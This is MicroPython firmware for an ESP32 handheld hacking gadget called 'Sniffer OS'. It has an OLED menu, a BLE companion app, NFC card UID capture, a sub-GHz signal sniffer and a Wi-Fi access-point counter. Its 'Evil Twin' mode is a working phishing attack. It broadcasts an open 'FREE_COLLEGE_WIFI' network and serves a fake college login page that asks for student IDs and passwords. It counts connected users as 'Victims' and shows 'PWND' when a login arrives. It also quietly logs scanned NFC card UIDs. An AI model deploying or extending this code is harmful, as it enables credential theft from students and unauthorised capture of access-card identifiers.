from machine import Pin, SPI, I2C
import machine
import ssd1306
import pn532
import time
import network
import socket
import os
import gc

# ==========================================
# 0. BLE COMPANION APP INTEGRATION
# ==========================================
import bluetooth
try:
    import flipper_ble
    ble = bluetooth.BLE()
    uart = flipper_ble.BLEUART(ble, "FLIP")
    print("BLE Server initialized for Web App!")
except Exception as e:
    print("BLE Init Error:", e)
    uart = None

# ==========================================
# 1. HARDWARE SETUP & SETTINGS
# ==========================================
i2c = I2C(0, scl=Pin(22), sda=Pin(21), freq=100000)
oled = ssd1306.SSD1306_I2C(128, 64, i2c)

try:
    nfc = pn532.PN532(i2c)
except:
    pass 

spi = SPI(1, baudrate=1000000, sck=Pin(18), mosi=Pin(23), miso=Pin(19))
csn = Pin(5, Pin.OUT)
csn.value(1)

btn_up = Pin(13, Pin.IN, Pin.PULL_UP)
btn_down = Pin(12, Pin.IN, Pin.PULL_UP)
btn_mid = Pin(26, Pin.IN, Pin.PULL_UP)

SETTING_SUBGHZ_LIMIT = 195 
SETTING_WIFI_THRESHOLD = 20
SETTING_STEALTH_MODE = False

# ==========================================
# 2. SPLASH SCREENS
# ==========================================
def boot_splash():
    oled.fill(0)
    oled.fill_rect(58, 4, 12, 12, 1) # Head
    oled.line(64, 0, 50, 15, 1)      
    oled.line(64, 0, 78, 15, 1)      
    oled.line(50, 15, 40, 25, 1)     
    oled.line(78, 15, 88, 25, 1)     
    oled.line(30, 25, 98, 25, 1)     
    oled.line(30, 25, 30, 45, 1)     
    oled.line(98, 25, 98, 45, 1)     
    oled.line(30, 45, 64, 63, 1)     
    oled.line(98, 45, 64, 63, 1)     
    oled.fill_rect(56, 40, 16, 12, 1) 
    oled.rect(60, 34, 8, 7, 1)        
    oled.fill_rect(63, 44, 2, 4, 0)   
    oled.line(34, 30, 44, 30, 1)
    oled.line(34, 35, 40, 35, 1)
    oled.line(94, 30, 84, 30, 1)
    oled.line(94, 35, 88, 35, 1)

    oled.show()
    time.sleep(2) 
    
    oled.fill(0)
    oled.text("SNIFFER OS", 25, 25, 1)
    oled.text("Loading...", 25, 40, 1)
    oled.show()
    time.sleep(1)

def shutdown_sequence():
    oled.fill(0)
    oled.text("powering off...", 10, 25, 1)
    oled.show()
    time.sleep(1)
    for i in range(16):
        oled.hline(0, i, 128, 1)
        oled.hline(0, 64-i, 128, 1)
        oled.show()
        time.sleep(0.02)
    oled.fill(0)
    oled.show()
    oled.poweroff() 
    machine.deepsleep()

# ==========================================
# 3. RADIO DRIVERS
# ==========================================
def write_strobe(strobe):
    csn.value(0)
    spi.write(bytearray([strobe]))
    csn.value(1)

def write_reg(addr, val):
    csn.value(0)
    spi.write(bytearray([addr, val]))
    csn.value(1)

def read_status(addr):
    csn.value(0)
    spi.write(bytearray([addr | 0x80 | 0x40]))
    val = spi.read(1)[0]
    csn.value(1)
    return val

def init_cc1101():
    write_strobe(0x30) 
    write_reg(0x0D, 0x10) 
    write_reg(0x0E, 0xB1) 
    write_reg(0x0F, 0x3B)
    write_reg(0x0B, 0x0C) 
    write_reg(0x10, 0xF5) 
    write_reg(0x3E, 0xC0) 
    write_strobe(0x34) 

def draw_alert_symbol(alert_state, title="RF ALERT !!", msg="Signal Detected!"):
    oled.fill(1 if alert_state else 0)
    color = 0 if alert_state else 1
    oled.text("!! " + title + " !!", 15, 2, color)
    oled.hline(20, 55, 88, color) 
    oled.line(20, 55, 64, 15, color) 
    oled.line(108, 55, 64, 15, color) 
    oled.fill_rect(62, 22, 5, 23, color) 
    oled.fill_rect(62, 49, 5, 5, color)
    if not alert_state: oled.text(msg, 10, 40, color)
    oled.show()

# ==========================================
# 4. TOOL MODULES
# ==========================================
def save_uid(uid):
    try:
        with open("uids.txt", "a") as file: file.write(uid + "\n")
        return True
    except: return False

def nfc_scanner_mode():
    oled.fill(0)
    oled.text("--- NFC MODE ---", 5, 5, 1)
    oled.text("Approaching Card...", 5, 25, 1)
    oled.text("[MID to Exit]", 5, 50, 1)
    oled.show()
    
    last_scanned = ""
    while True:
        ble_cmd = uart.get_cmd() if uart else None
        if btn_mid.value() == 0 or ble_cmd == "DPAD_OK": break
        if ble_cmd == "CLEAR_NFC_VAULT":
            try: os.remove("uids.txt")
            except: pass
            continue
            
        try: uid = nfc.get_uid()
        except: uid = None
            
        if uid and uid != last_scanned:
            save_uid(uid)
            last_scanned = uid
            oled.fill(0)
            oled.text("- TARGET SAVED -", 5, 5, 1)
            oled.text("UID:", 5, 25, 1)
            oled.text(uid, 5, 40, 1)
            oled.show()
            time.sleep(2) 
            
            oled.fill(0)
            oled.text("--- NFC MODE ---", 5, 5, 1)
            oled.text("Approaching Card...", 5, 25, 1)
            oled.text("[MID to Exit]", 5, 50, 1)
            oled.show()
        time.sleep(0.1)

def view_uids_mode():
    uids = []
    try:
        with open("uids.txt", "r") as f: uids = [line.strip() for line in f.readlines() if line.strip()]
    except OSError: pass 

    if not uids:
        oled.fill(0)
        oled.text("No UIDs Saved!", 5, 25, 1)
        oled.text("[MID to Exit]", 5, 50, 1)
        oled.show()
        while True:
            ble_cmd = uart.get_cmd() if uart else None
            if btn_mid.value() == 0 or ble_cmd == "DPAD_OK": return
            time.sleep(0.1)
        return

    current_line = 0
    max_lines = 4 
    
    def draw_list():
        oled.fill(0)
        oled.text("-- SAVED UIDS --", 0, 0, 1)
        for i in range(max_lines):
            idx = current_line + i
            if idx < len(uids): oled.text(f"{idx+1}.{uids[idx]}", 0, 15 + (i * 11), 1)
        oled.show()

    draw_list()
    time.sleep(0.3) 

    while True:
        ble_cmd = uart.get_cmd() if uart else None
        
        if btn_mid.value() == 0 or ble_cmd == "DPAD_OK": break
        elif btn_down.value() == 0 or ble_cmd == "DPAD_DOWN":
            if current_line + max_lines < len(uids):
                current_line += 1 
                draw_list()
            time.sleep(0.15)
        elif btn_up.value() == 0 or ble_cmd == "DPAD_UP":
            if current_line > 0:
                current_line -= 1 
                draw_list()
            time.sleep(0.15)
        time.sleep(0.05)

def subghz_sniffer_mode():
    global SETTING_SUBGHZ_LIMIT
    init_cc1101()
    alert_time = 0
    
    while True:
        ble_cmd = uart.get_cmd() if uart else None
        if btn_mid.value() == 0 or ble_cmd == "DPAD_OK": break
            
        write_strobe(0x34)
        raw = read_status(0x34)
        
        # ---> SEND REAL DATA TO YOUR WEB APP GRAPH! <---
        if uart and uart.is_connected():
            uart.notify(f"RSSI:-{raw}\n")
        
        if raw >= SETTING_SUBGHZ_LIMIT:
            alert_time = time.ticks_ms()
            
        oled.fill(0)
        if (time.ticks_ms() - alert_time) < 1000:
            oled.fill(1)
            oled.text("!! SIGNAL !!", 20, 25, 0)
            oled.text(f"RAW: {raw}", 30, 40, 0)
        else:
            oled.text("SUB-GHz SNIFF", 15, 5, 1)
            oled.text(f"RAW: {raw}", 10, 25, 1)
            oled.text(f"LIMIT: {SETTING_SUBGHZ_LIMIT}", 10, 35, 1)
            bar_w = int(max(0, min(120, (raw - 180) * 4)))
            oled.rect(4, 45, 120, 12, 1)
            oled.fill_rect(6, 47, bar_w, 8, 1)
            
        oled.show()
        time.sleep(0.05)
    
    write_strobe(0x36) 
    write_strobe(0x39) 
    csn.value(1)

def deauth_guard_mode():
    global SETTING_WIFI_THRESHOLD
    wlan = network.WLAN(network.STA_IF)
    wlan.active(True)
    
    while True:
        ble_cmd = uart.get_cmd() if uart else None
        
        if btn_mid.value() == 0 or ble_cmd == "DPAD_OK": break
        if ble_cmd == "START_DEAUTH":
            oled.fill(1)
            oled.text("DEAUTH ENGAGED", 10, 25, 0)
            oled.show()
            time.sleep(1)
            continue
            
        oled.fill(0)
        oled.text("SCANNING AIR...", 10, 5, 1)
        oled.show()
        
        nets = wlan.scan() 
        count = len(nets)
        
        oled.fill(0)
        if count > SETTING_WIFI_THRESHOLD:
            draw_alert_symbol(True, "WIFI ATTACK", f"APs: {count}")
            time.sleep(2)
        else:
            oled.text("WIFI MONITOR", 15, 5, 1)
            oled.text(f"APs Visible: {count}", 10, 25, 1)
            oled.text(f"Threshold: {SETTING_WIFI_THRESHOLD}", 10, 35, 1)
            width = int((count / SETTING_WIFI_THRESHOLD) * 100)
            oled.rect(14, 45, 100, 10, 1)
            oled.fill_rect(14, 45, width, 10, 1)
            oled.show()
            time.sleep(1) 

    wlan.active(False)

html_page = """<!DOCTYPE html><html><body style="font-family: Arial; text-align: center; padding-top: 50px; background-color: #f4f4f4;"><div style="background: white; padding: 20px; border-radius: 10px; display: inline-block; box-shadow: 0px 0px 10px #ccc;"><h2 style="color: #2c3e50;">College Secure Portal</h2><p>Please log in to access.</p><form action="/login" method="GET"><b>Student ID:</b><br><input type="text" name="user" style="padding: 10px; margin: 10px;"><br><b>Password:</b><br><input type="password" name="pass" style="padding: 10px; margin: 10px;"><br><br><input type="submit" value="Connect" style="background: #e74c3c; color: white;"></form></div></body></html>"""

def evil_twin_mode():
    ap = network.WLAN(network.AP_IF)
    ap.active(True)
    ap.config(essid="FREE_COLLEGE_WIFI", authmode=0) 
    
    oled.fill(0)
    oled.text("EVIL TWIN LIVE", 10, 5, 1)
    oled.text("SSID Broadcast:", 0, 25, 1)
    oled.text("FREE_COLLEGE_WIFI", 0, 35, 1)
    oled.show()

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('', 80))
    s.listen(5)
    s.settimeout(0.5) 

    while True:
        ble_cmd = uart.get_cmd() if uart else None
        if btn_mid.value() == 0 or ble_cmd == "DPAD_OK":
            ap.active(False) 
            s.close()
            break
            
        stations = ap.status('stations')
        oled.fill_rect(0, 50, 128, 14, 0) 
        oled.text(f"Victims: {len(stations)}", 25, 52, 1)
        oled.show()
        
        try:
            conn, addr = s.accept()
            request = conn.recv(1024).decode('utf-8')
            if "GET /login" in request:
                oled.fill(1)
                oled.text("!! PWND !!", 25, 20, 0)
                oled.text("Check Shell", 20, 40, 0)
                oled.show()
                time.sleep(3) 
            response = 'HTTP/1.1 200 OK\nContent-Type: text/html\nConnection: close\n\n' + html_page
            conn.send(response)
            conn.close()
        except OSError: pass 
        except Exception as e:
            if 'conn' in locals(): conn.close()

# ==========================================
# 5. SETTINGS MENU
# ==========================================
def settings_mode():
    global SETTING_SUBGHZ_LIMIT, SETTING_WIFI_THRESHOLD, SETTING_STEALTH_MODE
    selection = 0
    in_edit_mode = False 
    
    while True:
        ble_cmd = uart.get_cmd() if uart else None
        
        oled.fill(0)
        oled.text("-- SETTINGS --", 10, 0, 1)
        oled.hline(0, 10, 128, 1)
        settings_items = [
            f"SubGHz: {SETTING_SUBGHZ_LIMIT}",
            f"WiFi Lmt: {SETTING_WIFI_THRESHOLD}",
            f"Stealth:{'ON' if SETTING_STEALTH_MODE else 'OFF'}",
            "Wipe NFC Data",
            "System Info",
            "Back"
        ]
        start_idx = max(0, min(selection - 1, len(settings_items) - 4))
        end_idx = min(start_idx + 4, len(settings_items))
        
        for i in range(start_idx, end_idx):
            y_pos = 15 + ((i - start_idx) * 11)
            prefix = "* " if (i == selection and in_edit_mode) else ("> " if i == selection else "  ")
            oled.text(prefix + settings_items[i], 0, y_pos, 1)
        oled.show()

        if btn_up.value() == 0 or ble_cmd == "DPAD_UP":
            if in_edit_mode:
                if selection == 0: SETTING_SUBGHZ_LIMIT = min(255, SETTING_SUBGHZ_LIMIT + 1)
                if selection == 1: SETTING_WIFI_THRESHOLD = min(50, SETTING_WIFI_THRESHOLD + 1)
            else: selection = (selection - 1) % len(settings_items)
            time.sleep(0.15) 
            
        elif btn_down.value() == 0 or ble_cmd == "DPAD_DOWN":
            if in_edit_mode:
                if selection == 0: SETTING_SUBGHZ_LIMIT = max(0, SETTING_SUBGHZ_LIMIT - 1)
                if selection == 1: SETTING_WIFI_THRESHOLD = max(0, SETTING_WIFI_THRESHOLD - 1)
            else: selection = (selection + 1) % len(settings_items)
            time.sleep(0.15)
            
        elif btn_mid.value() == 0 or ble_cmd == "DPAD_OK":
            time.sleep(0.2) 
            if selection == 0 or selection == 1: in_edit_mode = not in_edit_mode
            elif selection == 2:
                SETTING_STEALTH_MODE = not SETTING_STEALTH_MODE
                oled.contrast(1 if SETTING_STEALTH_MODE else 255) 
            elif selection == 3:
                try: os.remove("uids.txt")
                except: pass
                oled.fill(0)
                oled.text("DATA WIPED!", 20, 25, 1)
                oled.show()
                time.sleep(1.5)
            elif selection == 4:
                oled.fill(0)
                oled.text("- SYSTEM INFO -", 5, 2, 1)
                oled.text(f"RAM: {gc.mem_free()} B", 0, 20, 1)
                oled.text(f"CPU: {machine.freq()//1000000} MHz", 0, 35, 1)
                oled.text("[MID to Exit]", 10, 55, 1)
                oled.show()
                while btn_mid.value() != 0:
                    bc = uart.get_cmd() if uart else None
                    if bc == "DPAD_OK": break
                    time.sleep(0.1)
                while btn_mid.value() == 0: time.sleep(0.1)
                time.sleep(0.2)
            elif selection == 5: break 
            time.sleep(0.1) 
        time.sleep(0.05)

# ==========================================
# 6. MAIN OS SCHEDULER (The Menu)
# ==========================================
menu_items = ["NFC Read", "Saved UIDs", "Sub-GHz Sniff", "Deauth Watch", "Evil Twin", "Settings", "Power Off"]
current_selection = 0

def draw_menu():
    oled.fill(0)
    oled.rect(0, 0, 128, 64, 1)
    oled.text("SNIFFER OS", 25, 5, 1)
    oled.hline(0, 15, 128, 1) 
    
    start_idx = max(0, min(current_selection - 1, len(menu_items) - 4))
    end_idx = min(start_idx + 4, len(menu_items))
    
    for i in range(start_idx, end_idx):
        y_pos = 20 + ((i - start_idx) * 11) 
        prefix = "> " if i == current_selection else "  "
        oled.text(prefix + menu_items[i], 5, y_pos, 1)
    oled.show()

boot_splash()
draw_menu() 

while True:
    ble_cmd = uart.get_cmd() if uart else None

    if btn_up.value() == 0 or ble_cmd == "DPAD_UP":
        current_selection = (current_selection - 1) % len(menu_items)
        draw_menu()
        time.sleep(0.2) 
        
    elif btn_down.value() == 0 or ble_cmd == "DPAD_DOWN":
        current_selection = (current_selection + 1) % len(menu_items)
        draw_menu()
        time.sleep(0.2) 
        
    elif btn_mid.value() == 0 or ble_cmd == "DPAD_OK":
        time.sleep(0.2) 
        
        if current_selection == 0: nfc_scanner_mode()
        elif current_selection == 1: view_uids_mode()
        elif current_selection == 2: subghz_sniffer_mode()
        elif current_selection == 3: deauth_guard_mode()
        elif current_selection == 4: evil_twin_mode()
        elif current_selection == 5: settings_mode()
        elif current_selection == 6: shutdown_sequence()
            
        draw_menu() 
        time.sleep(0.2)
        
    time.sleep(0.05)
